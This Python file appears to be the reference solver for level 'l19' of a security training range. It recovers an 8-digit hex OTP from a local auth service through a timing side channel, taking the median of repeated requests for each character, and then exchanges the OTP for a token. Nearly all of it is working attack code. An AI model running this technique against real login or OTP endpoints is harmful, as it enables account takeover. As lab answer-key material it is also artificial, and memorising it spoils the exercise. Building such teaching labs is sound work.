"""l19 预期解法：统计测量 + 逐位恢复 OTP，再换凭证。

做法与学员应当做的一致：
  1. 对两个实现各打一轮，确认只有一个的耗时随前缀变化（满足 cp1）；
  2. 逐位枚举，每个候选重复 3 次取中位数（噪声处理）；
  3. 拿到 OTP 后换凭证。
"""
from __future__ import annotations

import json
import statistics
import time
import urllib.error
import urllib.request

ALPHABET = "0123456789abcdef"
TRIES = 3


def _get(url: str) -> tuple:
    req = urllib.request.Request(url, headers={"User-Agent": "range-selftest/1.0"})
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    t0 = time.perf_counter()
    try:
        with opener.open(req, timeout=10) as resp:
            body = resp.read().decode("utf-8", "replace")
            return resp.status, body, time.perf_counter() - t0
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace"), time.perf_counter() - t0


def _measure(base: str, otp: str, tries: int = TRIES) -> float:
    times = []
    for _ in range(tries):
        _status, _body, dt = _get(f"{base}/api/verify?otp={otp}")
        times.append(dt)
    return statistics.median(times)


def solve(level, ctx, svcs):
    port = next(s["port"] for s in svcs if s["name"] == "auth")
    base = f"http://127.0.0.1:{port}"

    # 对照：v2 是常量时间，打若干次满足 cp1 并让学员看到“测不出来”的样子
    for _ in range(12):
        _get(f"{base}/api/verify_v2?otp=deadbeef")

    # 计时受机器负载影响：最多尝试两轮完整恢复，任意一轮成功即算
    last = ""
    for _attempt in range(2):
        guess = ""
        for _pos in range(8):
            best_ch, best_t = "", -1.0
            for ch in ALPHABET:
                t = _measure(base, guess + ch)
                if t > best_t:
                    best_t, best_ch = t, ch
            guess += best_ch
        last = guess
        status, body, _dt = _get(f"{base}/api/verify?otp={guess}")
        if status == 200:
            data = json.loads(body)
            token = data.get("token", "")
            if token:
                return token
    raise RuntimeError(f"计时恢复失败（噪声过大）：最后一次猜测 {last}；"
                       "可把 solvers/l19.py 的 TRIES 调大再跑")
